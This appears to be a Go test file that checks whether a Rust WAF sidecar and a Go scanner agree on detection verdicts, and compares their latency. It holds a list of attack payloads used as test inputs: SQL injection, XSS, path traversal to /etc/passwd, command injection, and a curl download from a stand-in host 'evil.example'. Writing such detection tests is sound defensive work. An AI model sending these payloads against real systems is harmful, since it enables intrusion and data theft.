package main

// guardrust_compare_test.go —— R1 影子对拍：Rust 内核与 Go 判定是否同口径。
//
// 只在 TSG_GUARD_SOCK 指向一个已启动的 tsg-guardd 时运行（见 scripts/guard-compare.sh）。
// 不进阻断路径：这里只回答两个问题——"判定一致吗""快多少"。

import (
	"os"
	"strings"
	"testing"
	"time"
)

func TestRustGuardParity(t *testing.T) {
	if os.Getenv("TSG_GUARD_SOCK") == "" {
		t.Skip("未设置 TSG_GUARD_SOCK（用 scripts/guard-compare.sh 跑）")
	}
	if _, err := rustGuardScan("ping", false); err != nil {
		t.Skipf("sidecar 不可用: %v", err)
	}

	benign := loadBenignCorpus(t)
	attacks := []string{
		"' OR 1=1 --", "1' UNION SELECT password FROM users", "<script>alert(1)</script>",
		"<img src=x onerror=alert(1)>", "hello; cat /etc/passwd", "a && whoami",
		"../../etc/passwd", "%2e%2e%2fetc%2fpasswd", "{{7*7}}", "${7*7}",
		"1; curl http://evil.example/x", "javascript:alert(1)", "sqlmap/1.7",
		"' or sleep(5) --", "admin'--", "UNION ALL SELECT 1,2,3",
	}
	var goHits, rustHits, mism int
	var goLat, rustLat []time.Duration
	check := func(s string) {
		t0 := time.Now()
		goHit := wafScanBody([]byte(s), true, false, false) != ""
		goLat = append(goLat, time.Since(t0))
		t0 = time.Now()
		hit, err := rustGuardScan(s, true)
		if err != nil {
			t.Fatalf("sidecar 调用失败: %v", err)
		}
		rustLat = append(rustLat, time.Since(t0))
		rHit := hit != ""
		if goHit {
			goHits++
		}
		if rHit {
			rustHits++
		}
		if goHit != rHit {
			mism++
			if mism <= 10 {
				t.Logf("口径差异: %q go=%v rust=%v(%s)", s, goHit, rHit, hit)
			}
		}
	}
	for _, s := range attacks {
		check(s)
	}
	for _, s := range benign {
		check(s)
	}
	t.Logf("样本 %d：Go 命中 %d，Rust 命中 %d，差异 %d", len(attacks)+len(benign), goHits, rustHits, mism)
	t.Logf("全量严格扫描 p50：Go %v / Rust %v", pct(goLat, 50), pct(rustLat, 50))
	// normal 档也要对：Go strict=false 只有路径穿越/命令注入两条，
	// 这条口径错了会把正常聊天打成 403。
	for _, s := range attacks {
		goHit := wafMatch(s, false) != ""
		rh, err := rustGuardScan(s, false)
		if err != nil {
			t.Fatalf("normal 档调用失败: %v", err)
		}
		if goHit != (rh != "") {
			mism++
			t.Logf("normal 档差异: %q go=%v rust=%v(%s)", s, goHit, rh != "", rh)
		}
	}
	// 长文本：这才是 Rust 真正该接的那一段（Go 在 12ms 量级）。
	for _, n := range []int{10_000, 100_000} {
		body := strings.Repeat("普通日志内容 ok ", n/16+1) + "' OR 1=1 --"
		t0 := time.Now()
		goHit := wafScanBody([]byte(body), true, false, false) != ""
		gd := time.Since(t0)
		t0 = time.Now()
		hit, err := rustGuardScan(body, true)
		rd := time.Since(t0)
		if err != nil {
			t.Fatalf("长文本调用失败: %v", err)
		}
		t.Logf("长文本 %d 字节：Go %v（命中 %v）/ Rust %v（命中 %v）", len(body), gd, goHit, rd, hit != "")
	}
}

func pct(ds []time.Duration, p int) time.Duration {
	if len(ds) == 0 {
		return 0
	}
	idx := len(ds) * p / 100
	if idx >= len(ds) {
		idx = len(ds) - 1
	}
	return ds[idx]
}
